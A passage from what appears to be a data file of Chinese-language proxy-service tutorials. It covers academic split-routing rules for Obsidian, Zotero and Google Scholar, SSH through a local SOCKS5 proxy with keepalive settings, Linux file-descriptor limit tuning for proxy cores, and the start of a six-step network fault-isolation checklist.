    seoDescription: '针对高校学生、学者与科研人员的纯粹文献检索与笔记同步场景，整理精准覆盖Obsidian社区插件市场、Zotero文献库云同步/PDF元数据抓取以及Google Scholar/arXiv/ORCID的低耗流、极稳固分流规则，兼指导如何配合仅10-30GB低月费高稳专线极简省钱达标。',
    primaryKeyword: 'Obsidian插件市场和Zotero同步代理',
    searchIntent: '科研学术 / 软件优化',
    lead: '做科研、写毕业论文或平时用笔记软件做学术积累的同学，根本不像看 4K 视频那样每月狂烧几百 G 流量——每个月实际上线也就查几百篇论文 PDF、在 **Obsidian** 里面更新一下社区插件市场、或者让 **Zotero** 后台把几十篇文献笔记和条目元数据跟云端同个步，整月加起来总消耗往往连 **10–25 GB** 都用不满！偏偏一没配对分流，不是 Obsidian 点开「第三方插件社区市场」死活转圈报错 `Failed to load community plugins`，就是上 Google Scholar 没查十篇就被机场共享破 IP 弹出一百次人机验证直接拒绝检索！',
    principleSummary: '科研工具链卡顿源于三大特性冲突：**1. Obsidian 社区插件与主题市场** 底层虽然依赖 Electron，但在实际插件列表刷新、安装下载阶段大量直连请求 GitHub (`raw.githubusercontent.com` / `github.com`) 且本身界面完全不提供单独 HTTP 代理填写栏（必须靠系统级 **TUN 模式** 或启动命令加 `--proxy-server` 接管！）；**2. Zotero 文献工具** 则极度看重系统 HTTP 代理以及与本地学校 VPN/CNKI 文献下载的共存边界；**3. Google Scholar 对高频并发和垃圾数据中心共享 IP 极其严厉敏感（一旦跟海量爬虫挤在廉价机场破 IP 上立马封 429/验证码！）**，因此科研人士最聪明的选择反而是挑选**低月费小流量但线路极其干净稳健、不超卖的口碑优质专线小包（如 15–20 元月付甚至 96 元年付优质合规线）**，配合精准规则把珍贵流量一滴不漏用在学术检索上。',
    sections: [
      {
        heading: '让 Obsidian 插件市场彻底不再转圈兼 Zotero 零障碍联网实操',
        paragraphs: [
          '如果你在使用桌面版 **Obsidian** 并点不开社区插件市场或者加载 GitHub 同步插件（如 `Obsidian Git`、`Remotely Save`）：最无脑痛快百分百通吃的做法是打开代理软件的 **`TUN` 虚拟网卡**——开启瞬间 Obsidian 自己以及底下全部社区插件拉取脚本直接飞速走通！',
          '若受限于极个别环境只能用普通 HTTP 端口 (`7890`) 而不开 TUN：对于 **Obsidian**（Electron 内核应用），只需要右键桌面快捷方式在目标后面追加参数 `--proxy-server=http://127.0.0.1:7890`；对于 **Zotero** 文献管理桌面端，虽然新版 Zotero 默认也尝试读系统代理，但在极其严控环境遇同步报错，同样可直接由系统全局代理/TUN 接管或者按官方 `network.proxy` 高级配置首选项精准填入本地代理端口，并确保把校内知网/校图书馆内网域名列入排除直连！',
        ],
      },
      {
        heading: '科研专属低耗流稳健分流规则集 + 防把校内文献资源库拖进外部代理',
        paragraphs: [
          '千万记住高校科研工作有一条跟一般上班族截然不同的大坑：**当你在宿舍用着校园网（甚至连着学校正版买断的校外访问 WebVPN/CARSI）下载知网 CNKI、万方以及校内购买好权限的 Elsevier / IEEE / Springer PDF 全文时——如果你把这些国际学术出版库域名（`ieee.org`、`sciencedirect.com`、`springer.com`）糊里糊涂丢进了香港或美国个人商业机场节点出去，那在学术出版商眼里你立刻从一个合法购买了全套校园下载权限的大学在校生变成了一个毫无权限的普通海外路人 IP，直接弹窗让你掏 39.95 美元买单篇 PDF！！** 因此在校园物理网内，切记只把真正学校没买或者明确被阻断的工具域（如 Google Scholar、GitHub、Obsidian 市场、Zotero 同步云、HuggingFace/AI）走代理，把学校买过机构权限的直通出版库及校园内网域放进高优 **`DIRECT` 直连白名单**！',
        ],
        codeBlock: {
          lang: 'yaml',
          title: '高校与科研人员专属分流清单（保障 Google Scholar/Obsidian/Zotero 兼保护校园机构权限）',
          code: `rules:
  # 1. 【保护学校机构文献下载权限！】当身处校园网有机构IP权限时，以下常规学术库保持直连绝不绕外丢失权限！
  # (注：若人已在校外无机构IP而靠校外VPN，或确认仅需走公开页面，再按自己实际身份权衡调动)
  - DOMAIN-SUFFIX,cnki.net,DIRECT
  - DOMAIN-SUFFIX,wanfangdata.com.cn,DIRECT
  - DOMAIN-SUFFIX,edu.cn,DIRECT
  # - DOMAIN-SUFFIX,sciencedirect.com,DIRECT   # 在校内校园网下载官方已购全文时强烈开启直连！

  # 2. 【科研同步与学术检索主力走高信誉稳定节点组】：
  - DOMAIN-SUFFIX,scholar.google.com,🎓 学术低耗稳健专线
  - DOMAIN-SUFFIX,arxiv.org,🎓 学术低耗稳健专线
  - DOMAIN-SUFFIX,zotero.org,🎓 学术低耗稳健专线
  - DOMAIN-SUFFIX,obsidian.md,🎓 学术低耗稳健专线
  - DOMAIN-SUFFIX,orcid.org,🎓 学术低耗稳健专线
  - DOMAIN-SUFFIX,github.com,🎓 学术低耗稳健专线
  - DOMAIN-SUFFIX,githubusercontent.com,🎓 学术低耗稳健专线`,
        },
      },
      {
        heading: '算一算学术用户的真实流量成本账：每年不到一百块也能买到极爽稳定体验',
        paragraphs: [
          '看清这一点极其省钱：学术研究群体往往根本不需要为了看高清剧去咬牙掏几百块买什么每月 500GB–1TB 的巨无霸大包套餐！参考本站在榜单（C1 篇目 TK-005、TK-012 与 TK-032）严密核算过的主流产品线：**只要规则配置精确（不让国内大软件及校内高清课程视频乱入消耗流量），选择榜单里如 `96 元/年`、月均仅几元钱起步甚至带有充足小额高质量专线包（或者每月 `60GB–120GB` 的基础档位如环球梯、极连云等高稳入口组合），就能支撑整整一年的文献查重、论文写作、Obsidian 插件/笔记同步及辅助 AI 阅读！** 把预算省下来投给真正纯净不封 Google Scholar 的高质量稳线，比贪图廉价大流量垃圾线舒服一百倍！',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我在宿舍通过正常代理去打开 Google Scholar（谷歌学术），搜索十来篇论文之后网页就突然弹出“我们的系统检测到来自您的计算机网络的异常流量 (Sorry... unusual traffic)”要求疯狂点红绿灯验证甚至彻底封住！',
      diagnosis: [
        '优先排查 **两件事**：① **绝不要在打开 Google Scholar 的浏览器里面装任何所谓“全自动一键批量秒下十万篇 PDF 爬虫扩展 / 暴力参考文献秒翻抓包辅助脚本”**，极短时间内连发几十条学术请求直接撞穿谷歌极度敏感的自动化防护阈值；',
        '② **更大概率是您此时选用的这个机场热门节点（尤其是排最前面的香港或美西低价节点）上面正巧同时间挤着一堆人在拿同个出口 IP 疯狂跑文献爬虫脚本把公共 IP 信誉分刷黑了！** 一遇到谷歌学术弹验证，停下手别狂点刷新，立刻在面板里把学术策略组切到同机场内另外一条冷门些地区线（如台湾、日本冷门节点或高质量低拥挤度原生线），往往当场立即可用恢复如初。',
      ],
    },
    riskAndRollback: {
      riskNote: '千万注意校内连接学校官方校园网或校外挂用大学官方 VPN（CARSI / EasyConnect / SSLVPN）拉文献的时候：**绝不要同时开着个人代理软件的强力 `TUN` 模式与校园 VPN 并发抢夺系统网卡和内部 DNS！** 两者打架不仅校外 VPN 当场崩溃连不上学校内网图书馆资源，还极易触发学校网络管理后台异常双网告警！需下载校内授权数据库文献时先把个人代理完全关闭，切至学校官方渠道下载完再切回个人学术整理工具。',
      rollbackSteps: [
        '如果遇到安装完某个不知名第三方来源的 Obsidian 插件同步脚本或者未知来源的 Zotero 外部插件后反而频频报错网络异常或莫名消耗大量不知名上传流量，立刻在对应软件禁用移除刚装的那款可疑外部插件，仅从正统官方市场渠道选用极高 Star 活跃维护的开源插件（如 `Obsidian Git` 官方源）。',
        '如配置了上述直连学术库规则后碰上自己本来就在校外没有任何校园授权、反而因为直连国内访问慢得打不开某家纯开源出版页面（例如 `arxiv.org` 下载几十 MB PDF），把对应纯开放获取免费预印本站点直接放进 `🎓 学术低耗稳健专线` 享受极速飞驰即可！',
      ],
    },
    faqs: [
      {
        q: '“为什么我用着正常的节点打开 Obsidian 插件市场还是报错加载不出来？是不是它还藏了别的域名？”',
        a: '极其常见且隐藏得极深的小细节！Obsidian 的插件列表、版本索引以及真正安装插件那几个 `.js`/`.json` 文件，全部托管下载自 **`raw.githubusercontent.com` 与 `github.com` 兼跳转 `objects.githubusercontent.com`**；同时部分热门第三方主题/插件可能涉及国内直连被污染的 `cdn.jsdelivr.net`！确保这些关联域名统统稳定穿过代理（或者最简单打开稳妥 **`TUN` 模式**一网端下），十秒内全部插件列表立马哗啦啦刷出来！',
      },
      {
        q: '“我在 Zotero 里装了个连接云端 WebDAV 免费国内网盘（如坚果云）同步附件的插件，开着代理会不会把它也绕去海外变超级慢呀？”',
        a: '会的，极其容易被误伤！如果你用国内云盘 WebDAV（如 `dav.jianguoyun.com`）来同步几个 GB 的 Zotero PDF 附件文件夹，一旦配置没包含该域名直连，所有 PDF 上下传全要经过境外机场绕一圈既龟速又烧光宝贵套餐！务必直接在配置规则顶部补上 **`DOMAIN-SUFFIX,jianguoyun.com,DIRECT`** 兼放到 `fake-ip-filter` 中，让学术文献附件走你千兆国内宽带闪电飞传！',
      },
    ],
    references: [
      { label: 'Obsidian Official Help: Community Plugins & Security Boundaries', url: 'https://help.obsidian.md/Extending+Obsidian/Community+plugins' },
      { label: 'Zotero Official Documentation: Syncing & Proxy Settings', url: 'https://www.zotero.org/support/sync' },
    ],
    relatedSlugs: [
      'student-and-light-user-under-100-yuan-annual-guide',
      'annual-96-yuan-club-four-brands-comparison',
      'corporate-proxy-pac-and-personal-proxy-isolation',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-34',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-247',
    slug: 'ssh-over-socks5-jump-host-and-keepalive',
    shelf: 'C6',
    title: '管理海外服务器 5 分钟不动就 SSH 断线？`ServerAliveInterval` 与通过本地 SOCKS5 代理中转 SSH 实战',
    seoTitle: 'SSH通过本地SOCKS5代理连接海外服务器：ProxyCommand与心跳保活防断线',
    seoDescription: '解决国内开发者直接SSH连接欧美日新加坡VPS或跳板机时卡字掉帧、呆坐五分钟不动必定报client_loop send disconnect Broken pipe彻底掉线的折磨，提供~/.ssh/config标准化ServerAliveInterval心跳兼本地SOCKS5代理ProxyCommand零感流畅封装配置。',
    primaryKeyword: 'SSH通过本地SOCKS5代理连接海外服务器',
    searchIntent: '服务器运维 / SSH',
    lead: '用电脑在终端敲 SSH 连上一台美国或欧洲的海外云服务器部署程序，最烦的两件事轮流折磨人：第一是敲一个 `ls` 按下回车半秒钟之后屏幕上才慢吞吞跳出一个字母，甚至时不时遇到本地运营商直连丢包直接冻住界面；第二则是刚刚切去浏览器查两分钟文档再回来敲终端——命令行直接冷冰冰弹出一句 **`client_loop: send disconnect: Broken pipe`** 断开重连，正在里面跑的调试进程全毁了！',
    principleSummary: 'SSH 的“极慢卡字”兼“5分钟就自己断开”全因两件事：**1. 跨洋裸直连 SSH `22` 端口极易在晚高峰遭到普通骨干网低优丢包干扰，通过本地高速稳定的代理端口（比如走机场专线建立起一条极其丝滑零丢包的加密 SOCKS5/HTTP 中转，用 `ProxyCommand` 把 SSH 塞进专线出口）能将终端敲字延迟瞬间拉顺并摆脱直连拦截；2. 家庭光猫和代理中转路由器通常会在 `180–300 秒` 无字节传输后清扫回收空闲会话，必须在 `~/.ssh/config` 配上应用层主动保活参数 `ServerAliveInterval 30` 与 `ServerAliveCountMax 6`（每隔 30 秒往服务器端悄悄发一帧零干扰 SSH 心跳包续命），才能做到哪怕挂一整天不动也稳稳不断线！**',
    sections: [
      {
        heading: '透彻理解：`ServerAliveInterval` 为什么比单纯调整本地代理的 `keep-alive` 更管用？',
        paragraphs: [
          '前面在 TK-116 我们探讨过传输层 TCP Keep-Alive，但在真实生产运维环境里，许多严苛的企业网关、云负载均衡以及代理软件的空闲清理阈值仅仅认准**“应用层是否真正发出了加密有效载荷数据 (`Payload`)”**——纯粹底层零字节的 TCP 空探测包常常在半路路由器甚至 NAT 设备面前根本不计入活跃通讯寿命延长！',
          '而在 OpenSSH 官方原生客户端配置的 **`ServerAliveInterval 30`**，会真实地在已经建立好的 SSH 加密隧道里面发送一道标准微小的 SSH 协议层加密请求帧并要求服务端回一句加密响应 (`keepalive@openssh.com`)！在中间任何代理软件和光猫防火墙的眼睛里，这条连接每隔 30 秒就在老老实实进行加密数据往来，彻底不会把它当成死尸连接清理踢掉（兼且如果真断网超过了连续 6 次 × 30 秒无应答，客户端也能及时自己报错退出而不像僵尸挂死一小时）。',
        ],
      },
      {
        heading: 'Windows、macOS 与 Linux 完美封装：一条 `~/.ssh/config` 通吃代理连线加防掉线',
        paragraphs: [
          '千万别傻傻每次手打一长串 `-o ProxyCommand=...` 去连服务器！在个人用户目录下的 `~/.ssh/config` 配置文件里面写一个按特定前缀模式分组的配置段落（**注意：严禁把 `ProxyCommand` 错写到涵盖所有主机的全通配 `Host *` 上面，否则你连局域网内网虚拟机或者公司内网跳板机也傻傻冲进外部代理门里连不通了！** 可以专门设定一套独立命名规律如 `Host *.prod.vps` 或者显式给海外服务器起专属别名，同时注意 Windows 与 macOS/Linux 调用的转换工具差异）。',
        ],
        codeBlock: {
          lang: 'ini',
          title: '~/.ssh/config 优雅接入本地 7890 SOCKS5/HTTP 代理兼保持全天候心跳不掉线示范',
          code: `# 全局无害安全心跳保活配置（适合几乎所有正常需要防5分钟假死的SSH连接）：
Host *
  ServerAliveInterval 30
  ServerAliveCountMax 6
  TCPKeepAlive yes

# 仅为特定需要借道本地 7890 代理直穿海外的高稳服务器配置（切勿放在全部内网机器上！）：
Host my-us-vps
  HostName 203.0.113.10
  User ubuntu
  Port 22
  # macOS / Linux (使用带 SOCKS5 支持的 netcat / nc 或 ncat)：
  ProxyCommand nc -X 5 -x 127.0.0.1:7890 %h %p
  # 若为 Windows Git for Windows 用户请将上面一行替换为 Git 自带 connect.exe：
  # ProxyCommand connect -S 127.0.0.1:7890 %h %p`,
        },
      },
      {
        heading: '警惕用“机场公用端口”连接 SSH 的两项工程细节（防封 22 端口兼防中间告警）',
        paragraphs: [
          '配置完毕高高兴兴敲 `ssh my-us-vps` 之前还有两项实用提示：**第一，少数严格防滥用扫描的商用机场节点为了防坏蛋扫全网服务器暴力破解密码，直接禁掉了出向的默认 `22` 端口**（表现为其他网页都极快，唯独连你海外 VPS 的 22 端口永远秒超时或者直接报错 `Connection closed`！遇到此类节点策略时，若你自己可管那台服务器，可以安全在服务端安全合规改设一个非常用独立合规高端口兼配好安全防火墙限制、或者切换另外一条未拦截 22 口的稳健专线节点即可解决；**第二，绝不忽略首次验证或者中途突变的服务器 `Known Hosts` 指纹警报**，详见 TK-207，确保安全验明指纹再操作！**）。',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我在 macOS 写了 `ProxyCommand nc -X 5 -x 127.0.0.1:7890 %h %p`，一执行 `ssh` 却报错 `nc: invalid option -- X` 或者 `kex_exchange_identification: Connection closed by remote host`！',
      diagnosis: [
        '查两处极具代表性的发行版命令微差：**① 确认你机子里的 `nc` 究竟是不是支持 SOCKS5 协议的 OpenBSD `nc`（macOS 原配正是 OpenBSD 版本，完美支持 `-X 5 -x`；而部分较旧或精简版 CentOS / Debian / Alpine 装的是不带 `-X` 选项的 `netcat-traditional` 甚至 `busybox nc`！）**。如果是某些 Linux 机器遇到报错不支持 `-X`，在对应系统安装 **`nmap-ncat`** (`ncat --proxy-type socks5 --proxy 127.0.0.1:7890 %h %p`) 或者最省心通用直接装轻量级的 `connect-proxy`；',
        '② **若报错出在 `kex_exchange_identification: Connection closed by remote host`（已经敲开本地代理，但刚转去机场端就被狠心关了大门）**：90% 概率正是这台机场出口机**屏蔽限制了出向 `TCP 22` 端口**，试着把服务端的 SSH 端口改为支持或者换个同机场允许访问 22 端口的其他区域节点（如切去美西/新加坡）往往立即连通！',
      ],
    },
    riskAndRollback: {
      riskNote: '如果在自己常用服务器的 `~/.ssh/config` 里面把 `ProxyCommand` 不加区分直接塞进了顶部的 `Host *` 通配块里，你会发现下一秒想连进旁边测试机 `ssh root@192.168.10.50` 或者公司内网开发板时，电脑也傻傻把这个内网请求送进 7890 端口找代理转发导致当场报错连接失败（而且假如机场节点关闭了访问私网段还会直接全盘卡死）！',
      rollbackSteps: [
        '万一因为本地某个临时代理关机或者换了端口造成配置好的 `ssh my-us-vps` 突然连不上，可以临时通过在命令里加一行覆盖标志瞬间跳过 `~/.ssh/config` 里写的 `ProxyCommand` 恢复直连验证：`ssh -o ProxyCommand=none my-us-vps`！',
        '遇到无论如何调试连接依旧出现频繁敲字停顿极难忍受的场景（比如跨海做极长耗时编译安装、部署跑半小时深度学习测试防掉线断开全功尽弃），**在远端服务器上养成永远进终端先挂起运行 `tmux` 或 `screen` 持久化会话再开始干活的好习惯**——就算本地网彻底炸断开一百遍，重新连上去一秒找回原完整无损工作现场！',
      ],
    },
    faqs: [
      {
        q: '“我电脑代理已经开了 **`TUN` 全局接管模式**，敲 `ssh` 直连我海外 VPS 时是不是根本不需要配置那个 `ProxyCommand` 了呀？”',
        a: '确实如此！只要你本机运行着健康开启且接管全域的 **TUN 虚拟网卡**（兼确认当前机场出口支持 22 端口出向，无防火墙阻拦），你直接敲普通的 `ssh user@server_ip` 就已经会自动安安静静走过 TUN 专线出去了；**但是上面写进 `Host *` 里面的那几行 `ServerAliveInterval 30` 心跳保活参数哪怕在开 TUN 时依然无比宝贵有效**，它依然是护航你 5 分钟不敲字绝不断掉长连接的唯一核心防线！',
      },
      {
        q: '“在这个 `ProxyCommand` 里用 `-X 5` (SOCKS5) 和用 `-X connect` (HTTP CONNECT，例如 `connect -H` 或 `nc -X connect`) 哪一种对于 SSH 兼容性更强、会泄密吗？”',
        a: '无论经由本地 HTTP CONNECT 还是 SOCKS5 穿到你的同一台代理端口（如 `mixed-port: 7890`），它们建立起管道之后，**内部跑的全是端到端严格非对称加密的完整 SSH 双向密文通道，安全性与抗偷窥程度完全百分百等价**！不过针对极少数只开放单一 HTTP 代理出口或者仅支持 HTTP CONNECT 而不支持 SOCKS 协议的企业内网端口网关，使用 HTTP `CONNECT` (`nc -X connect` / `connect -H`) 的适应能力还要比纯 SOCKS5 更加顽强一点。',
      },
    ],
    references: [
      { label: 'OpenSSH Official ssh_config(5) Manual (ProxyCommand & ServerAliveInterval)', url: 'https://man7.org/linux/man-pages/man5/ssh_config.5.html' },
      { label: 'OpenSSH Official User Documentation', url: 'https://www.openssh.com/manual.html' },
    ],
    relatedSlugs: [
      'ssh-host-key-verification-and-mitm-alert',
      'git-https-and-ssh-over-443-proxycommand',
      'dial-timeout-and-tcp-keepalive-idle-tuning',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-34',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-248',
    slug: 'proxy-memory-leak-and-fd-limit-ulimit-tuning',
    shelf: 'C6',
    title: '长跑几天后代理内核吃掉 4GB 内存或报 `too many open files`？文件描述符 `ulimit` 限制调优与排查',
    seoTitle: '代理内核报too many open files ulimit调优：LimitNOFILE与内存泄漏诊断',
    seoDescription: '彻底解决Linux旁路由、容器或高并发开发机在长期运行Mihomo/sing-box代理几天后突然报错too many open files导致全面瘫痪、或者驻留内存异常持续攀升的问题，详解Linux默认1024文件描述符上限阻塞根因、systemd LimitNOFILE=1048576修复与lsof监控指令。',
    primaryKeyword: '代理内核报too many open files ulimit调优',
    searchIntent: '运维排查 / 系统限制',
    lead: '在自己的 Linux 服务器、Docker 容器或 N100 软路由上连续跑了一周 `mihomo` 或 `sing-box` 一直稳如泰山——可某天下午团队并发跑起爬虫、或者不小心有人在下面开了个高并发下载/Docker 连续构建拉镜像，软件突然在一瞬间全军崩溃报错停摆，打开系统日志赫然一行红字刺眼夺目：**`accept tcp: accept4: too many open files`（打开文件数过多）**！或者明明没多少人连，后台核心内存占用怎么两天里悄悄飙到几个 G 不回头？',
    principleSummary: '在 Unix / Linux 世界里 **“一切皆文件 (`Everything is a file`)”**——你的代理进程每建立一条新的客户端连线兼每向外对接机场节点建立一条物理连线、每读写一次规则文件兼打开一张 Socket 插座，通通都要消耗操作系统分配的**文件描述符（File Descriptor, FD）槽位**！不少老版本发行版和极简系统容器为了防止野蛮脚本死循环默认给单一普通进程划死的上限只有可怜的 **`ulimit -n = 1024`（仅仅一千零二十四个！**）——高并发随便几百个并发请求一瞬间叠加起来立刻击穿 `1024` 天花板全盘瘫痪！而在 systemd 下配置 **`LimitNOFILE=1048576`**（并排查真正引起句柄不释放或内存暴涨的半开死连接与 `geodata` 加载参数）方能实现 7×24 小时全年零故障稳态运行。',
    sections: [
      {
        heading: '理解为什么 `1024` 软限制极易瞬间被一个普通浏览器并发请求直接踩爆',
        paragraphs: [
          '千万别以为“只有我自己一台电脑用代理，哪里来的几千个连接”！现代浏览器打开一个包含五十张碎片卡片、广告追踪与流式接口的重型网页，一次就能一口气迸发上百个并行 Socket；再加上一个客户端连接进代理软件内部**至少成双消耗 2 到 3 个 FD**（1 个连入客户端插座 + 1 个外部发往机场节点的出站插座 + 内部 DNS 查询与日志管道）——如果背后还挂着几个 Docker BuildKit 构建器、爬虫脚本或者某款没做好直连豁免不断尝试重连的 P2P 软件，短短几秒钟就能轻轻松松堆满 `1024` 个连接描述符直接把整个代理内核锁死报错拒接新请求！',
        ],
      },
      {
        heading: '查明进程真正被限制的上限及 `systemd` 服务级永久解锁 `LimitNOFILE` 实操',
        paragraphs: [
          '千万小心一个最常见的排查失误：**你在终端敲一句 `ulimit -n` 看到的数字仅仅是你自己当前交互 Bash 登录窗的限额，完全不等于后台正在跑着的 `mihomo` / `sing-box` 系统级 systemd 服务真实生效拿到的限额！** 必须通过读取那个正在跑的活进程自己的内核真实限制表 `/proc/<PID>/limits`（看 `Max open files` 这一行），兼在对应的 systemd service 文件加入标准 `LimitNOFILE` 才能彻底救活服务！',
        ],
        codeBlock: {
          lang: 'bash',
          title: '精准查验运行中代理进程的真实 FD 上限与活跃句柄总数兼 systemd 扩容配置',
          code: `# 1. 查出核心 PID 兼检查内核真实分配给它生效的 Max open files 上限（警惕出现 1024！）：
PID=$(pidof mihomo || pidof sing-box)
grep "open files" /proc/$PID/limits

# 2. 实时统计该核心当下究竟已经打开占用了多少个文件句柄/Socket 连接：
ls -1 /proc/$PID/fd | wc -l

# 3. 修改对应的 systemd 服务覆写 (例如 sudo systemctl edit mihomo) 加入高上限：
# [Service]
# LimitNOFILE=1048576

# 4. 保存后重载配置重启服务生效：
# sudo systemctl daemon-reload && sudo systemctl restart mihomo`,
        },
      },
      {
        heading: '如果同时遇到内存占到几 GB 降不下来（疑似内存泄漏 / 缓存失控）怎么精准治本？',
        paragraphs: [
          '一旦排除文件描述符爆仓，如果真的在 Linux 小主机或者路由器发现代理进程常驻物理内存 (`VmRSS`) 莫名持续数日不断攀升吃到数 GB 不回落，别轻易一口咬定核心软件有恶性内存泄漏，顺藤摸瓜重点排查三处元凶：**1. 是不是打开了 `geodata-loader: standard` 兼挂载了一堆庞大未清理的重复正则 `.list` 规则集**（参照 TK-080 改用 `memconservative` 或者全换紧凑低占用 `.mrs`/`.srs` 二进制规则集，瞬间降压百兆级别）；**2. 排查是否存在某种僵尸半开死连接/UDP 超时永不回收的恶意程序在疯狂建立连接却从不正常关闭**（进管理面板按持续时长排序查看连接列表，找出上万个存活几小时不动的废旧半死连接兼适度调整 `tcp-keep-alive` 超时回收）；**3. 检查配置中如启用了过于激进的 `Fake-IP` 全持久化或庞大的内存大日志缓存队列无限制堆积**——若属于 Go 运行时暂时懒得把已经归零的废弃内存还给操作系统（`Go` 语言 GC 机制特性），在内存极其紧张的机器可合理设限 `GOMEMLIMIT` 督促及时回收清理！',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我已经在宿主机改了 `/etc/security/limits.conf` 把系统全局上限设到一百万且重启了终端，可跑到后台的 Docker 容器或者 systemd 服务还是照样报 `too many open files`！',
      diagnosis: [
        '非常经典的 Linux 系统管控盲区：**`/etc/security/limits.conf` 只管通过普通 PAM 登录认证进来的终端用户交互会话，对于由 `systemd` 直接拉起的守护服务 (`Service`) 以及跑在隔离限制下的 `Docker` 容器默认往往根本不听它的！**',
        '针对 `systemd` 托管的内核服务，必须在 systemd service 文件（或通过 `systemctl edit` 建立的 `override.conf`）内部明确写死 **`LimitNOFILE=1048576`**；而如果是跑在 **Docker 容器** 内的代理镜像，必须在 `docker run` 加入 `--ulimit nofile=1048576:1048576`（或在 `docker-compose.yml` 写入 `ulimits: nofile: soft: 1048576 hard: 1048576`），再进容器查一遍 `/proc/1/limits` 确认生效才彻底治好！',
      ],
    },
    riskAndRollback: {
      riskNote: '调高 `LimitNOFILE` 仅仅是把系统人为捆住的那只安全小框扩大放生正常的并发请求（绝不能靠它来掩盖某个已经被黑客扫爆或内部 P2P BT 狂发十万个连接泄露的故障代码漏洞！）。如果发现即使把上限放大到百万级别、实际活跃打开句柄依然在每天成千上万直线往上疯涨不降，说明某个内网设备已经失控或者配置出现了自循环广播风暴，必须立刻查抓元凶 IP 拦截止损！',
      rollbackSteps: [
        '当发现面板连接数和 `/proc/<PID>/fd` 打开数暴涨失控，第一时间打开代理管理 UI 的「Connections（连接监控）」页面按来源设备 IP 兼按并发数量倒序排列，瞬间抓出究竟是内网哪一台机器或哪一个程序在一分钟狂开几千根无意义连接并针对性将其豁免断流查杀。',
        '如配置 `GOMEMLIMIT` 时不小心设得太极端苛刻（比如在跑着极大规则集的系统强行死锁 `32MiB`），会导致 Go 进程狂做垃圾回收停顿甚至直接触发 OOM 闪退，适当调升或恢复动态自适应回收留足 30%–50% 缓冲余量。',
      ],
    },
    faqs: [
      {
        q: '“我在 macOS 桌面运行代理软件会不会也遭遇这个 `too many open files` 的 1024 上限报错啊？”',
        a: '会的！而且 macOS 出厂对普通命令行启动的终端和部分非高上限配置进程默认给的 **`ulimit -n` 往往才极其可怜的 `256`！** 幸好优秀的图形客户端（如新版 Clash Verge Rev、Surge、Stash）自己在启动内核前常常会向操作系统主动调用 `setrlimit` 申请把上限拔升到上万级别；唯独当你自己在终端手工裸跑原生下载来的 CLI 工具或者自己写的伴生脚本并发极大时（例如跑极高并发爬虫兼压测工具），务必提前在终端运行 `ulimit -n 65536` 顺手抬高当前会话上限免得无端暴雷。',
      },
      {
        q: '“如果只是正常家庭普通五台设备每天刷视频查资料，怎么大概评估我的软路由跑 `mihomo` 或 `sing-box` 正常会占多少内存跟多少个 FD？”',
        a: '极其轻量安心的基数参考：一个优化良好（采用 `.mrs` 或 `.srs` 规则集、没有狂开多余庞大无用黑名单）的现代网关核心，在服务五口之家正常上网时常驻物理内存仅仅约 **`35MB–90MB`** 左右，而同时活跃打开的文件描述符总数平时绝大多数时间里甚至只有区区 **`80–250` 个**上下！只有遇到软件有异常死连积压、BT 全开狂抢连或无休止日志堆积时才会脱离常规轨迹飙升。',
      },
    ],
    references: [
      { label: 'freedesktop.org systemd.exec Official Docs (LimitNOFILE)', url: 'https://www.freedesktop.org/software/systemd/man/latest/systemd.exec.html#LimitNOFILE=' },
      { label: 'Linux man7 lsof(8) & proc(5) File Descriptor Limits', url: 'https://man7.org/linux/man-pages/man5/proc.5.html' },
    ],
    relatedSlugs: [
      'geodata-loader-standard-vs-memconservative',
      'linux-gateway-rp-filter-and-conntrack-tuning',
      'openwrt-flash-wear-and-tmpfs-log-protection',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-35',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-249',
    slug: 'six-step-network-fault-isolation-flowchart',
    shelf: 'C6',
    title: '代理全线瘫痪时的终极六步定位法：从物理网卡、系统时间、DNS、订阅更新到节点回落逐层剥离',
    seoTitle: '梯子突然全部节点超时六步排查法：自底向上网络故障隔离核对流程',
    seoDescription: '彻底告别网络一出故障就盲目重装软件、瞎改配置文件和乱买新机场的焦虑！提供一套标准化的“自底向上六步故障剥离体检清单(Fault Isolation Checklist)”，教你在5分钟内精准划分问题究竟卡在本地物理宽带、电脑系统时间/VPN冲突、DNS解析、订阅同步过期、节点单点波动还是应用软件自身。',
    primaryKeyword: '梯子突然全部节点超时六步排查法',
    searchIntent: '排障总纲 / 方法论',
    lead: '昨晚睡前还顺畅无比，今天早上一开电脑打开浏览器，海外网页全部转圈白屏、终端超时、点开代理测速全红一片！这一秒几乎所有人都会血压飙升：是宽带抽风了、电脑昨晚系统更新搞坏了、机场老板跑路了，还是浏览器插件出毛病了？千万别盲目一通胡删配置重装软件乱按重置，拿出一张严谨的 **“自底向上六步故障隔离清单”**，五分钟之内像高级运维一样一步不漏直接锁定病根！',
    principleSummary: '计算机网络与代理通道就像一栋六层叠起来的高楼——**底层（物理网卡与时间）不稳，上面全歪；下面五层通了、唯独最顶上应用层自己作妖，盲修下面也白搭！** 标准化的隔离排查原则是严格的 **“由下往上逐层剥离 (Bottom-Up Isolation)”**：**L1 基础物理联网验证（关掉代理先试能不能通国内网） → L2 系统时钟校验与并发隧道冲突（防时间偏移 90s 全灭与双开冲突） → L3 本地 DNS 解析真伪核实（查有没有死锁或残留失效 Fake-IP） → L4 机场账号有效期与最新订阅拉取同步（防欠费停机或入口已换域名） → L5 跨协议与多入口容灾测试（区分单节点挂还是全节点挂/是否被禁 UDP） → L6 应用端独立变量/浏览器策略验证**。',
    sections: [
      {
        heading: '终极六步体检流水线（每次断网严格照从 1 到 6 走一遍绝不错过！）',
        paragraphs: [
          '**第 1 步（L1 物理通断基线测试）**：第一时间先暂停或者退出你的代理客户端，打开浏览器试开 `baidu.com` 或在终端 `ping 223.5.5.5`！如果连代理彻底关了都打不开国内百度、或者酒店 Wi-Fi 压根还没点弹出认证页——证明是你家里光猫掉线或 Wi-Fi 没交费，跟梯子半毛钱关系没有！',
